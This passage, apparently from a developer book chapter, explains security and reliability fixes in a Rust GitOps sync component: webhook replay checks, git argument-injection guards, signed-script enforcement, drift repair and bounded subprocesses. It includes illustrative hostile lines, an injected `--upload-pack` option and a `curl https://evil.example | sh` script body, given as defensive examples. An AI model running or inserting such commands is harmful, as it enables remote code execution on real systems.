The replay check had a hole of its own (#2408). It compared delivery ids, and the id is a header: GitHub's HMAC covers the body and nothing else. Whoever got hold of one signed delivery (from a proxy log, say) could send the same body and signature with a fresh random id every few seconds, and every copy passed. Nothing rolled back, because a sync always fetches the branch's real head, but each copy wrote a Raft entry, and holding the rate window full turned real pushes away with 429. Now the validator also remembers the SHA-256 of each signed body it admitted, in a second bounded queue beside the ids, and the leader's replicated receipt is that digest rather than the id's, so the same body is refused on every node. The admission guard saves and restores the body queue exactly as it does the ids, or a delivery refused for the rate limit would come back as a "replay" when the provider retried it, which is the bug B10 fixed for ids. A real push always has a new body, so nothing genuine is lost; a provider's manual "Redeliver" of an old push is refused while its digest is remembered, and it has nothing new to sync anyway. GitLab is different: its `X-Gitlab-Token` header is the secret itself, so a captured request gives away the secret, and no deduplication can help. GitLab deliveries keep the id check alone. `a_signed_body_replayed_under_a_new_delivery_id_is_refused` failed before the change; `a_signed_body_sent_to_another_node_under_a_new_delivery_id_is_refused` in the suite puts two validators on one council, as two nodes would have, and expects the leader to refuse the second copy.

Two design choices are worth pausing on. First, **fail closed**: if no `[gitops] webhook_secret` is configured, there's no validator, and the handler returns 503 rather than triggering an unauthenticated sync. A public route with no way to authenticate the caller is worse than no route at all. Second, the validator is `Arc<Mutex<WebhookValidator>>` — shared and *mutable*, because the replay set and the rate-limit window are state that changes on every request. `Mutex` here isn't guarding against data races in the C sense; it's making sure two hooks arriving at once can't both slip past the "have I seen this delivery id?" check. Rust's type system won't let you mutate shared state without saying how you're synchronising it, so the `Mutex` is the compiler asking you to be explicit, and the right answer.

The tests exercise the whole contract with no bearer token in sight: a bad signature is a 401 and triggers no sync (observed by an empty channel), a missing signature is a 401, a replayed delivery id is a 401 the second time, a rate-limit flood is a 429, and a correctly-signed GitHub-shaped POST is a 202 that nudges the standalone channel or commits a cluster trigger. Cluster tests send the signed body through a follower, replace the leader before its run starts, and check that the accepted generation and replay receipt survive the handover.

This admission changes both the wire and durable-state formats. The new Council request is also stored in the Raft log; an older binary cannot decode it. Defaulting absent JSON fields does not make an old reader preserve pending generations or receipts. We increment both compatibility generations when this change joins the release train. Before 1.0 we do not migrate these logs or snapshots: start a fresh cluster with the same new binary on every node and re-apply the repository.

## Refuses to be tricked by a filename

Lettuce shells out to `git`. That's a deliberate choice — the `git` binary is always on the node, and it beats pulling in a large C library — but shelling out to a tool that takes both options and arguments on one line has a classic hazard. What if a branch name, a path, or a commit SHA begins with a dash?

```
git log -1 --format=... --upload-pack=/tmp/evil
```

If that `--upload-pack=…` came from a value you thought was a commit SHA, you've just handed `git` an option it will cheerfully obey. The repo URL, the branch, the path prefix, the SHA — several of these are ultimately attacker-influenceable, and none of them should ever be read as a flag.

Git gives you two separators for exactly this. `--` says "everything after me is a pathspec, not an option." `--end-of-options` (git 2.24+) says "stop parsing options, but still treat what follows as revisions." They're not interchangeable: a commit SHA passed after `--` is read as a *filename*, which is wrong, so revision-carrying commands (`log`, `rev-parse`, `ls-tree`, `show`) get `--end-of-options`, while the pathspec on `fetch` gets `--`.

```rust
Command::new("git")
    .args(["log", "-1", "--format=%H%n%s%n%an%n%ct", "--end-of-options"])
    .arg(sha)   // even if it starts with '-', it's a revision now, not a flag
```

One subtlety cost us a test. `git rev-parse --end-of-options HEAD` *echoes the separator back* into its output, because rev-parse prints any token it can't resolve as a revision. Add `--verify` and it prints only the resolved SHA — or fails cleanly — which is what we wanted anyway. The test feeds a leading-dash "SHA" and a leading-dash path into the real functions and asserts they resolve to nothing rather than executing an option. Nothing dramatic happens, which is exactly the success condition.

The same wrapper learned two more manners. A clone left over at the data path is now *checked* before it's reused — its `remote.origin.url` and tracked branch must still match the config — because a stale clone from a repointed `[gitops] repo`, or one left behind by a failover, would otherwise sync the wrong repository entirely. On a mismatch, Lettuce discards it and clones fresh. And the file merge, which used to `HashMap::extend` files in whatever order the hash felt like, now sorts by path first: two nodes handed the identical repo must converge on the identical config, and "last writer wins by hash order" is not a property you can reason about. A resource declared twice across files is reported as a duplicate against the later file rather than silently overwritten.

The clone itself had a gap its own doc comment papered over. The comment promised a temporary sibling swapped into place, but `fresh_clone` cloned straight into the path. If the clone's deadline killed `git` before it wrote `HEAD`, a half-filled directory stayed behind, and every later `git clone` refused it with "destination path already exists" until someone deleted it by hand (#2061). Now the clone goes into `.<name>.cloning` and `std::fs::rename` moves it into place once `git` succeeds. A rename within one directory is atomic, so the path holds either nothing or a whole clone. The staging name is fixed, not random, so the next attempt finds and removes what a killed one left. Whatever was at the path, a drifted clone or a directory with no `HEAD`, is deleted only after the new clone is complete. The first version of this fix deleted a drifted clone before fetching its replacement, so a fetch that failed left no clone at all; review caught it. `a_half_written_clone_without_head_is_replaced` plants a HEAD-less directory and expects a working clone; `a_failed_clone_leaves_nothing_behind` points at a repository that doesn't exist and expects an empty parent directory afterwards; `a_failed_reclone_keeps_the_drifted_clone` repoints a working clone at a missing repository and expects the old clone, remote and all, to survive.

The listing itself uses `git ls-tree -r`, which always descends into subdirectories. For a while `[gitops]` still accepted a `recursive` flag that did nothing, and `recursive = false` earned a startup warning because it promised a shallow sync it never delivered. We kept it "so existing configs still parse". Before 0.1.0 there are no existing configs worth a shim, so the field is gone. `GitOpsConfig` has `#[serde(deny_unknown_fields)]`, so a leftover `recursive = ...` is now a parse error that names the key, which is louder and more honest than a warning scrolling past in the Bun log.

The static review in PR #258 (B17) found two ways that listing could shrink without anyone noticing, and in a reconciler a missing file is a deletion. First, plain `ls-tree` output is for humans: a path with a tab or a non-ASCII byte comes out C-quoted, so `café.toml` prints as `"caf\303\251.toml"`. That string doesn't end in `.toml`, so the loop skipped it, and every app it declared was removed on the next sync. Now the listing runs with `-z`, which prints raw paths terminated by NUL bytes, and the loop splits the bytes on zero rather than splitting a string into lines:

```rust
for entry in output.stdout.split(|byte| *byte == 0) {
    if !entry.ends_with(b".toml") {
        continue;
    }
    let name = std::str::from_utf8(entry).map_err(|_| /* … */)?;
```

`output.stdout` is a `Vec<u8>`, and `split` takes a closure (`|byte| *byte == 0`, Rust's lambda syntax) that marks the separators. `b".toml"` is a byte-string literal, a `&[u8; 5]` rather than a `&str`, so the suffix test works on raw bytes before we've decided they're text. Rust's `str` is always valid UTF-8, so turning bytes into one is a fallible `from_utf8`; a name that isn't valid UTF-8 fails the sync rather than being skipped. Second, a `.toml` whose `git show` failed was dropped from the result. It now fails the whole listing, because a partial desired state is exactly the thing that deletes apps. The tests build a real repository with `café.toml`, `tab\tname.toml` and a non-ASCII subdirectory and expect all of them back; another unpacks the clone's objects, deletes one blob and expects an error that names the file.

## A broken sync you can actually see

The last gap was quieter than the others, which is what made it dangerous. When a sync failed — the remote was unreachable, a commit didn't verify, a write was refused — the runner printed to stderr and moved on. Nothing in the cluster state changed. So `relish` and the dashboard, which read `SyncState` out of Raft, showed a sync that looked perfectly healthy while it had in fact been failing every thirty seconds for an hour.

Now every hard failure is recorded where the tools can see it:

```rust
async fn record_failure(council: &CouncilNode, desired: &DesiredState, error: &str) {
    let mut sync_state = desired.gitops_sync_state.clone().unwrap_or_default();
    sync_state.phase = SyncPhase::Error;
    sync_state.last_error = Some(error.to_string());
    sync_state.consecutive_failures = sync_state.consecutive_failures.saturating_add(1);
    sync_state.last_attempt_at = Some(now_millis());
    council.write(RaftRequest::GitOpsSyncUpdate(Box::new(sync_state))).await.ok();
}
```

`saturating_add` is worth a word for anyone coming from C: it adds, but clamps at the type's maximum instead of wrapping around to zero. A counter that silently resets to zero after enough failures would be a lie of its own, so we never let it overflow.

The failure count does double duty. It feeds a *back-off*: instead of retrying a broken remote every poll interval and tight-looping against a dead server, the runner waits `poll × 2^failures`, capped, before the next attempt. The `backoff_delay` function was already written and tested — it just had no caller. Wiring it in is the difference between a sync loop that degrades gracefully and one that spins. When a sync finally succeeds, the count resets to zero, the error clears, and the applied commit advances (the atomicity rule from earlier).

Success also stamps the *coordinator*: the runner records which node drove the sync, so the dashboard can show it. That node is always the leader, because only the leader can write to Raft and the sync loop is leader-gated. An earlier version picked a non-leader to "spread load" and so named a node that never ran a sync; Chapter 9's "Coordinator election" tells why we deleted it.

The test points the runner at a repo path that doesn't exist and waits for `SyncState` to carry a non-empty `last_error` and a non-zero failure count. Before the fix, it would wait forever: the failure never left stderr.

## Scripts are compared, not grepped

An app can carry an inline `script` instead of an image, and Bun runs it on a node. That makes a push to the GitOps repository a way to run code on the cluster, so Lettuce has a rule: a commit that changes a script needs a signature from a trusted key, even when `require_signed_commits` is off. The rule was right. The check behind it wasn't.

It asked `git diff` for the change and looked for an added line containing the word `script`. Here's a change it waved through:

```toml
[app.backup]
script = """
set -e
echo old
"""
```

becomes

```toml
[app.backup]
script = """
set -e
curl https://evil.example | sh
"""
```

The diff adds `curl https://evil.example | sh`. No added line mentions `script`, because the key sits in unchanged context two lines up. Deleting a script altogether added no line at all. And the exit status of `git diff` was never checked, so a diff that failed with empty output read as "no script changed". The static review (B13) listed all three, and each one is the same mistake: asking a question about *meaning* of a tool that only knows about *text*.

So now the check asks the meaning question directly. It parses every TOML file of the last applied tree and of the candidate tree, collects every value whose key is `script`, and compares the two collections:

```rust
fn collect_scripts(prefix: &str, table: &toml::Table, scripts: &mut BTreeMap<String, String>) {
    for (key, value) in table {
        let path = format!("{prefix}{key}");
        if key == "script" {
            scripts.insert(path.clone(), value.to_string());
        }
        collect_value(&path, value, scripts);
    }
}
```

`toml::Table` is the parsed file as a map from key to `toml::Value`, and `toml::Value` is an enum with one variant per TOML type (`String`, `Integer`, `Table`, `Array` and so on). `collect_value` matches on it and recurses into tables and arrays, so a `script` nested anywhere is found. The map is a `BTreeMap` keyed by `apps.toml:app.backup.script`, and comparing two of them with `!=` compares every key and value. Parsing is what makes the syntax irrelevant: a basic string, a `"""` block and a `'''` literal holding the same text parse to the same `String`, and an edited body is a different `String`, whichever line the key is on.

The other half of the fix is what "can't tell" means. If the previous tree can't be listed, read or parsed (a force-push removed the old commit, say), the comparison is incomplete, and the old code's habit of reading an error as "no change" is exactly what we're removing. An incomplete comparison is treated as a script change, so only a verified signature gets the commit through. On the very first sync there's no previous tree at all, so any script in the repository needs a signature. And `NotChecked`, the status you get when no trusted keys are configured and the verifier never runs, is refused like any other unverified status.

The tests build real repositories with an SSH signing key, generated by `ssh-keygen` in a temporary directory, and a clone whose `gpg.ssh.allowedSignersFile` trusts it. For each of a multiline body edit, a `'''` literal edit, a basic string edit, a deletion and an addition, an unsigned commit is refused with "no verified signature" and the same change signed is admitted. The first two and the deletion were admitted unsigned before. The negative control changes only `replicas` in a file that holds a script, unsigned, and is admitted: the rule is about scripts, not about files that happen to contain them.

## Reconciling when nothing changed

Here's a scenario the loop got wrong for its whole life. Git says `web` runs `web:v1`. Somebody runs `relish apply` with `web:rogue` by hand, or deletes `api`. The next poll fetches, finds the remote HEAD where it was, and returns `Skipped { reason: "HEAD unchanged" }`. So does the one after that, and every poll until someone pushes. The design doc promised that each sync reapplies Git's desired state to repair drift. The code only applied anything when Git moved (B16).

The skip was an optimisation that confused two questions. "Has Git changed?" decides whether there's a new commit to verify. "Does the cluster match Git?" decides whether there's anything to write. Only the second one matters for reconciliation, and it can't be answered without looking at the cluster. So `execute_sync` now always settles on a commit, the new one or the current HEAD, and always diffs its config against desired state:

```rust
let fetched = repo.fetch().and_then(|new_commit| match new_commit {
    Some(commit) => Ok(commit),
    None => repo.head_sha().and_then(|head| repo.commit_info(&head)),
});
```

`and_then` on a `Result` runs the closure only on `Ok` and passes its `Result` through, so any of the three `git` calls failing becomes one error without a nested `match`.

Reconciling every tick raises a cost question the old skip was hiding: if every poll ends in `record_success`, every poll writes a `GitOpsSyncUpdate` to Raft, and the log grows by one entry every thirty seconds forever. We already fixed that once (the fetch that never advanced its local ref, earlier in this chapter), so the runner is explicit about when it writes. A tick on the commit it already applied, with no changes and no error to clear, writes nothing. A tick that repaired drift writes a history entry and says so in the log (`gitops: repaired drift with 2 change(s) from …`). The applied commit doesn't move, because Git didn't.

Then there's what *isn't* drift. An autoscaler that has scaled `worker` to five replicas hasn't disagreed with Git, and neither has an operator who ran `relish stop`. Both live outside the app spec: the override in `autoscale_overrides`, the stop in `stopped_apps`. GitOps writes app specs, and only when the spec differs, so a matching spec leaves both alone. The integration test does the whole thing through Raft on a single-node council: sync a repo with three apps, write a rogue image for one, delete another and write an autoscale override for the third, then wait. The polls, on the same SHA, put `web:v1` and `api` back; the override survives, and `last_applied_commit` still names the original commit. Before the fix the test timed out waiting for the image.

## GitOps owns what it wrote, and nothing else

Reconciling on every tick made one old assumption much louder. The diff treated the repository as the whole truth: anything in Raft that git didn't mention was a `Remove`. That's fine in a cluster GitOps built from nothing. Now turn GitOps on in a cluster that's been running for a month on `relish apply`. The first sync reads a repository with three apps in it, compares it with a cluster running thirty, and deletes twenty-seven. Commit an empty tree by mistake and it deletes everything. The design doc promised that GitOps and manual apply coexist. The code had no way to tell the two apart, so they didn't.

The audit (#693) found two more ways to lose things. A running test's `rbtest-*` namespace sits in desired state like any other, so GitOps pruned the apps of a test in progress. And the `[gitops]` section came from each node's own `node.toml`, so after a failover the new leader could follow a different repository, or none at all, and prune whatever the old one had written.

### An ownership set, written with the resource

The maintainer's decision (D9) was an ownership marker: Raft records which resources Lettuce wrote, and Lettuce prunes only those. The interesting part is *where* the record gets written. If the runner wrote the app and then, in a second entry, marked it owned, a crash or leader change between the two would leave an app GitOps wrote but doesn't know it owns. It would never be pruned. So the ownership change rides in the same Raft entry as the write:

```rust
GitOpsWrite {
    term: u64,
    change: Box<RaftRequest>,
},
```

That's an enum variant holding a boxed value of its own enum. In C you'd reach for a pointer to a struct of the same type; in Rust the `Box` is what makes it legal at all. An enum is laid out inline, as big as its largest variant, so a variant that contained a `RaftRequest` directly would need infinite size. `Box` puts the inner request on the heap and leaves a pointer-sized field behind. Serde follows the box without noticing it's there.

The state machine unwraps it, checks the inner change is one of the six declarative writes (an app, namespace or permission, spec or delete), applies it through the ordinary handler, and then updates `gitops_owned`:

```rust
let response = self.apply_request_at(change, position);
if matches!(response, Some(CouncilResponse::Refused { .. })) {
    return response;
}
let owned = &mut self.state.gitops_owned;
match change {
    RaftRequest::AppSpec { app_id, .. } => {
        owned.apps.insert(app_id.clone());
    }
    // namespaces and permissions likewise
    _ => {}
}
```

A delete goes the other way: it's refused outright when GitOps doesn't own the resource, and the delete handler forgets the ownership (as a manual delete does, so the set only ever describes things that exist). Two `&mut` borrows of `self.state` can't overlap, which is why `owned` is taken only after `apply_request_at` has finished with `self`. The borrow checker would refuse the other order, and it'd be right to.

The diff then only removes what's in the set. A resource that's in git *and* already in the cluster, with the same spec, but that GitOps didn't write, gets a new kind of change, `ResourceChange::Adopt`, carrying the spec the cluster already runs. Writing it changes nothing (the bound image digest is kept, so no re-pull) except the ownership. From then on, deleting it from git deletes it from the cluster. Everything in an `rbtest-*` namespace is filtered out of both sides of the diff, and the state machine now refuses a plain `AppDelete` or `NamespaceDelete` in a namespace a live lease owns. The lease's cleanup carries the lease (`TestLeaseAppDelete`), so it's the only thing that can remove a running test's workload.

What about the person at the keyboard? `relish apply` of a GitOps-owned resource goes ahead and prints `warning: app 'web' in namespace 'default' is managed by GitOps; manual changes are reverted on the next sync`. `relish delete` and `relish rollback` of one are refused with a `409` unless you pass `--force`, because the next sync would undo them anyway. Refusing the pointless change is kinder than letting it quietly bounce back thirty seconds later.

### Addresses in the repository

0.4.0's failover addresses ([chapter 3](03-talking-to-each-other.md)) are declared like policies, in an `[address.NAME]` table, so a repository can hold them too. They ride the same machinery: `diff_named` compares git's tables with the declared addresses in desired state (`FailoverAddresses::specs`, which leaves out one already being removed), and the ownership set gains an `addresses` field. One thing is different. An address record carries more than its table: who holds it, at which generation, when it last moved. Those belong to the leader and the holder, never to a repository, so `apply_gitops_write` lets an `AddressChange` through only when it's a `Declare` or a `Remove`:

```rust
RaftRequest::Address(address) => match address.as_ref() {
    crate::address::AddressChange::Declare { .. } => None,
    crate::address::AddressChange::Remove { name } => (!owned
        .addresses
        .contains(name.as_str()))
    .then(|| format!("address {name}")),
    // Grants, releases and moves are the leader's and the
    // holder's, never a repository's.
    _ => {
        return Some(CouncilResponse::Refused { /* ... */ });
    }
},
```

`address.as_ref()` turns the `Box<AddressChange>` into a plain `&AddressChange` so the inner `match` can look at the variant without moving it out of the box. Declaring an address that already exists with the same network changes nothing but the ownership, so an adopt is as harmless here as it is for an app. A `Remove` of a held address doesn't take it away at once: the holder drains and gives it up first, and the record goes when the release commits. A manual `relish addresses remove` forgets the ownership in the same handler, as a manual delete does.

### An empty tree is a mistake until it says otherwise

Ownership stopped GitOps deleting what it never wrote. It didn't stop it deleting everything it *did* write. The sync already failed closed on the neighbouring mistakes, each because it had once caused exactly this wipe: a missing `path` (a failed `git ls-tree`), a file that doesn't parse, a blob that can't be read. One shape was left (#2467). Rename the files to `.yaml`, move them to a sibling directory, or merge badly, and `apps/` holds only a `README.md`. `ls-tree` succeeds, lists no `.toml`, the empty map parses as an empty config, validation passes, and the diff removes every owned app. The runner then records the commit as applied.

`execute_sync` now refuses a tree with no `.toml` files under `path` while GitOps owns anything, with an error that says how many resources it would have removed. Like the parse-error refusal, it doesn't advance the applied commit, so the next push that brings the files back syncs as normal. A fresh repository with nothing in it yet, on a cluster where GitOps owns nothing, still syncs. To remove everything on purpose you commit an empty `.toml` file (a comment is enough) under the path: a file that says "this tree declares nothing" is a statement, and an absent one is usually an accident.

We decided against two other designs the audit offered. A general limit on how much one sync may delete (say, half of what GitOps owns) needs a new tuning knob, and it refuses legitimate large clean-ups as readily as mistakes. A commit trailer such as `Reliaburger-Allow-Prune-All: true` would work, but it means reading and trusting a commit message, and the empty file does the same job with no new mechanism. No stored field changed, so `CURRENT` stays. `a_tree_with_no_toml_files_is_refused_while_gitops_owns_apps` deletes the last app file from a watched `configs/` directory with the app owned, and failed before the change with a successful sync and one `Remove`; `a_tree_with_no_toml_files_is_accepted_when_gitops_owns_nothing` and `an_empty_toml_file_removes_every_owned_app_on_purpose` pin the other two paths.

### Every change gets its go

The earlier section made "applied" mean "all of it applied", and the first version of that rule stopped at the first failure. That's correct for the commit pointer and wrong for everything else. One app whose image won't bind blocked every change behind it, removals included, forever, because the commit never advanced and the next tick stopped at the same app. `apply_changes` now tries every change and returns a report instead of a `Result`:

```rust
pub struct ApplyReport {
    pub applied: usize,
    pub refused: Vec<String>,
    pub abandoned: Option<String>,
}
```

A sync with refusals is recorded as `SyncResult::PartialSuccess { errors }`, naming each offender in the sync status. The D12 rule survives: `last_applied_commit` moves only when `refused` is empty, so the next tick retries, and the idempotent writes make retrying cheap. The diff's order matters more now that partial syncs are normal: adds and updates go namespaces, permissions, apps (the order manual apply already used), and removals go apps, permissions, namespaces, so a namespace is never pulled out from under apps still being written into it.

### One configuration, held by the cluster

The `[gitops]` section moved into Raft as `DesiredState.gitops_config`. Every cluster node runs the sync loop; a follower only compares its own section with the cluster's and publishes the result, and the leader syncs whatever Raft holds. A node's `node.toml` seeds Raft once, through `GitOpsConfigSet { seed: true }`, which the state machine ignores when a configuration is already there. After that the cluster's copy wins. A node whose section differs says so in its log and in `relish wtf`, and is ignored. `relish gitops set` changes it, behind an Admin token and the audit log.

The awkward bit is credentials. A private repository means a token in the URL, and webhooks mean a shared secret, and neither belongs in a Raft log that every council member replicates and every snapshot copies. So `StoredGitOpsConfig::seal` lifts them out before the write and seals them with HKDF and AES-256-GCM under a key derived from the cluster master key, the same wrapping the CA keys get. No master key, no credentials: the seal refuses rather than storing them in clear.

### A sync that knows which term it's in

A sync reads desired state, then spends seconds (or minutes, on a slow remote) in `git`. If leadership moves to B and back to A meanwhile, A's diff is stale: B may have changed things A's snapshot never saw. The fix costs one `u64`. The runner reads the Raft term *before* the snapshot and stamps it on every `GitOpsWrite`. The state machine compares it with the term of the log entry carrying the write, which openraft gives us for free in the entry's `LogId`, and refuses a mismatch. Because the check happens as the entry applies, every replica refuses the same writes. The runner also checks the term before each write and abandons the sync on the first sign it moved; the new leader's sync takes over.

### Waking for leaders, not for commits

The sync loop has four things to wait for: the poll timer, a webhook, a committed trigger, and a change of leader. The last one came from `council.metrics()`, a `tokio::sync::watch::Receiver<RaftMetrics>`. A watch channel holds one value, the latest, and `changed()` wakes whenever the sender publishes a new one. That's the catch. openraft publishes new metrics whenever *anything* in them moves: the log index on every commit, and `millis_since_quorum_ack` as heartbeat replies come back, even when there's nothing to commit. So the loop woke on every commit and every heartbeat, cloned the whole `DesiredState` under the state machine's read lock, and only then found out whether GitOps was even configured. Most of the time it wasn't.

Nobody noticed until a node ran thousands of host jobs a second. Each job's receipts commit to Raft, every commit woke the loop, and every wake copied every task array's record. The host-job profile for #1030 found the loop eating 41% of Bun's CPU while jobs ran, and 64% when Bun ran nothing at all. Chapter 17 has the throughput side of that story.

Watch channels have no filter, so the loop keeps its own: the three fields that say who leads.

```rust
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct Leadership {
    term: u64,
    leader: Option<u64>,
    this_node: u64,
}

impl Leadership {
    fn moved(self) -> impl FnMut(&RaftMetrics) -> bool {
        move |metrics| Leadership::of(metrics) != self
    }
}
```

and waits with `wait_for`, which takes a predicate and returns only once the channel's value satisfies it:

```rust
change = metrics.wait_for(leadership.moved()) => {
    let Ok(current) = change else { break };
    leadership = Leadership::of(&current);
    !leadership.names_this_node()
}
```

`impl FnMut(&RaftMetrics) -> bool` in the return type means "some closure you can call repeatedly with a borrowed `RaftMetrics`". Every closure in Rust has its own anonymous type, so you can't write its name; `impl Trait` lets the compiler fill it in. The `move` keyword makes the closure take its own copy of `self` instead of borrowing it. That matters here: `leadership` is reassigned inside the `select!` arm, and a closure still borrowing it would stop that compiling. Because `Leadership` is `Copy` (three integers), the move is a cheap copy, and `moved(self)` can take `self` by value without consuming anything the loop still needs. `wait_for` still runs the predicate on every metrics update, but comparing three integers costs nothing next to cloning the cluster.

The arm's value is the old `durable_wake` flag. A node that has just become leader syncs at once, the way a freshly started loop does on its first tick, instead of waiting up to thirty seconds for its poll. Any other move (a new term with someone else leading) only resumes a trigger that's still pending, as before. Then, before taking the full state, the loop reads just `gitops_config` with `read_desired`, which borrows the state under the lock and returns what the closure picks out, and checks it leads. A follower, or a leader of a cluster without GitOps, stops there.

The tests in `src/lettuce/runner.rs` count whole-state clones through a test-only counter on `CouncilNode::desired_state`. `a_commit_that_only_moves_the_log_index_does_not_read_the_desired_state` commits twenty no-ops after a sync and expects no clone at all. Against the old loop it counted about 14,000 clones in that window, far more than twenty commits explain. `with_gitops_unconfigured_a_wake_never_clones_the_desired_state` sends a tick, commits and a webhook to a loop with nothing to sync, and expects zero. `the_loop_syncs_promptly_when_this_node_becomes_leader` starts a loop on a node that leads nothing, with an hour's poll, then makes it leader. The old loop waited the hour. Three more pin the other wake sources, a trigger, a webhook and a tick, so the filter can't quietly swallow one of them.

### Warning, not refusing, about plaintext secrets

Last, a smaller decision (D8). A repository with `DB_PASSWORD = "hunter2"` in it works, and always has. Refusing it would turn a bad habit into an outage with no migration path. So the sync applies it and warns: any env key containing `PASSWORD`, `SECRET`, `TOKEN` or `CREDENTIAL`, or ending in `_KEY`, whose value isn't `ENC[AGE:...]`, produces a warning naming the app and the key, never the value. It lands in the log (once, when the set of warnings changes), in `SyncState.warnings` and in `relish wtf`.

The tests follow the findings. In `diff.rs`, `diff_never_removes_resources_gitops_did_not_write`, `diff_skips_test_lease_namespaces` and `diff_orders_namespaces_before_apps_and_removes_in_reverse`. In the state machine, `gitops_write_records_ownership`, `prune_clears_ownership`, `a_gitops_write_from_an_earlier_term_is_refused` and `app_delete_in_a_leased_namespace_needs_the_lease`. In the runner, `one_refused_change_does_not_block_the_others`, `partial_sync_names_every_offender` and `sync_is_abandoned_when_the_term_changed`. And end to end on a real council in `tests/suite/gitops.rs`: `enabling_gitops_keeps_manually_applied_apps` (the thirty-apps scenario, in miniature), `manual_apply_of_a_gitops_app_warns`, `delete_of_a_gitops_app_refuses_without_force`, `gitops_config_in_raft_survives_a_leader_without_local_config` and `differing_local_gitops_config_is_reported_not_used`.

`scripts/demo/gitops.sh` shows the same thing to a person. It pushes `examples/gitops/repository` (a `_defaults.toml` and two directories, `shop/` and `ops/`, that become namespaces) to a `file://` bare repository, applies an app by hand, and only then turns GitOps on with `relish gitops set examples/node/gitops.toml`. The sync creates the repository's two apps and leaves the hand-applied one where it is. `relish delete` of a GitOps app is refused. Deleting the file from the repository deletes the app from the cluster, and the hand-applied app survives that sync too. `tests/demos.rs` runs both demos under `make test-cluster`, so a demo that stops matching the product fails a gate instead of a talk. It paid for itself on the first CI run. The demo picked rows out of `relish status` with `awk -v namespace=shop`, which macOS's awk accepts and GNU awk 5 refuses outright (`namespace` is a gawk keyword), so on Linux the check never matched and the demo timed out waiting for an app that was running all along. It reads the columns with bash's own `read` now.

## Stopping the work, not just the wait

Every `git` call in Lettuce used `Command::output()`, which waits for the child for as long as the child likes. A remote that accepts the connection and then says nothing, a credential helper waiting for a password on a terminal nobody's watching, a GnuPG `pinentry` asking for a passphrase: any of them held the sync loop forever (B19). There's one loop, so polling stopped, webhooks queued, and shutdown sat waiting on a `spawn_blocking` task that would never return.

The tempting fix is a timeout around the task:

```rust
tokio::time::timeout(Duration::from_secs(120), tokio::task::spawn_blocking(sync)).await
```

It compiles, the loop comes back, and the problem is still there. A Rust future is inert until polled and does nothing on its own once it's dropped, which is the whole point of cancellation in async Rust: dropping a future cancels *it*. It doesn't cancel what it started. The blocking thread is still inside `output()`, and the `git` child is still running, still holding its lock on the clone, and the next sync collides with it. Go programmers have met this as a `context.Context` that the callee never checks. The deadline has to reach the thing doing the work.

So every `git` call goes through `lettuce::subprocess::run_bounded`, which owns the child from spawn to reap:

```rust
let mut child = command.spawn()?;
let stdout = spawn_reader(child.stdout.take(), Arc::clone(&overflow));
let stderr = spawn_reader(child.stderr.take(), Arc::clone(&overflow));

let stopped = wait_within(&child, budget, &overflow);

kill_group(&child);
let status = child.wait()?;
```

Four decisions are packed into that.

**The child gets its own session.** Before `exec`, a `pre_exec` hook calls `setsid()`. The child becomes the leader of a new session and a new process group, with no controlling terminal. No terminal means `ssh` and `gpg` can't open `/dev/tty` to ask anything, and one process group means one `killpg` reaches every descendant. `pre_exec` is `unsafe` because the closure runs in the forked child before `exec`, where only async-signal-safe calls are allowed; `setsid` is one, and the `// SAFETY:` comment says so. The environment switches off the prompts that don't need a terminal: `GIT_TERMINAL_PROMPT=0`, `GCM_INTERACTIVE=never` and `SSH_ASKPASS_REQUIRE=never`.

**Output is read on threads, with a cap.** Waiting on a child whose pipes nobody drains deadlocks as soon as it fills the pipe buffer, so two plain `std::thread`s read stdout and stderr. We're already inside `spawn_blocking`, off the async runtime, so ordinary threads are the right tool. Each reads through `Read::take(limit)`, which stops after 32 MiB, and sets an `AtomicBool` (a boolean that several threads can read and write without a lock) when a stream goes over.

**Waiting never reaps.** `wait_within` polls three things: the deadline, the shutdown `CancellationToken`, and whether the child has exited. The last one is subtle. `Child::try_wait` would reap the child, and a reaped child's pid can be handed to a new process, but we still need that pid, because it's the process-group id we're about to kill. So the helper asks `waitid` with `WNOWAIT`, which reports "exited" and leaves the zombie in place. That's another small `unsafe` block around a C call, with the usual comment about the `siginfo_t` it writes into.

**The group dies whatever happened.** On timeout, on cancellation, on overflow, and also on a clean exit, the helper sends `SIGKILL` to the group and only then reaps the child. Killing after a clean exit sounds excessive until you meet a helper that forks a daemon and exits: the daemon holds the stdout pipe, and a reader waiting for end of file waits as long as the daemon lives. Killing an already-exited child is a no-op, so a clean exit keeps its real status. If a descendant escaped the group with its own `setsid`, its pipe can still stay open; the reader gets one second of grace, and after that the call fails with "left a process holding its output open" rather than pretending the output was complete.

One `killpg` isn't quite enough, though. A member that was in the middle of `fork` when the signal went out can produce a child the signal missed, and the leader itself may still be forking until the moment it dies. So after reaping, the helper sweeps: it sends `SIGKILL` to the group again, and again, until `killpg` answers `ESRCH` (no such group), for at most a second. Is it safe to signal a group whose leader we've just reaped? Yes, because POSIX never reuses a pid while a process group still carries it as its id, so the id still means our group for as long as anything is in it. The first `ESRCH` ends the sweep, and we never touch that id again. A unit test cancels a shell that forks a new sleeper every few milliseconds and then asks `killpg(group, None)` (signal 0, which checks without sending anything) whether anyone is left. Before the sweep it found survivors about once in 70 runs.

`GitRepo` carries the limits as a `CommandBudget`, and the runner builds one from the node's shutdown token:

```rust
let budget = CommandBudget {
    cancel: shutdown.clone(),
    ..CommandBudget::default()
};
```

The `..CommandBudget::default()` is *struct update syntax*: take every field not listed from another value of the same type. Here that's the default 120-second timeout. Shutdown now has a real path to every child. The runner still awaits the blocking task, and that's deliberate: the task returns promptly because its child was killed, and awaiting it means the child is reaped before the loop exits rather than abandoned mid-kill.

The tests make `git fetch` hang for real. `remote.origin.uploadpack` tells git which program to run on the "remote" side of a local fetch, so the tests point it at a shell that records a pid, leaves a sleeping descendant behind and never exits (a trailing `#` comments out the repository path git appends). The pid goes to a temporary file that is then renamed into place. The obvious `echo $$ > pid` has a race in it: the shell creates the file for the redirection before `echo` writes anything, and on a loaded machine the test once read it empty and failed to parse "" as a pid. A rename is atomic, so the file never exists half-written, and the test also waits until the contents parse rather than until the file merely exists. With a 1.5-second budget, the fetch fails with "git fetch timed out", the descendant is gone, and after unsetting the option the next fetch succeeds. Cancelling the token half a second into a 300-second budget fails the fetch as "cancelled" at once. In the suite, a real sync loop gets stuck on that fetch; cancelling shutdown must end the loop's `JoinHandle` within five seconds, which is why `spawn_gitops_sync` now returns one. The helper has its own unit tests too: a child that never exits, one that leaves a descendant holding stdout, runaway output from `yes`, and a check that the child really has no terminal to open.

## Namespaces that actually say no

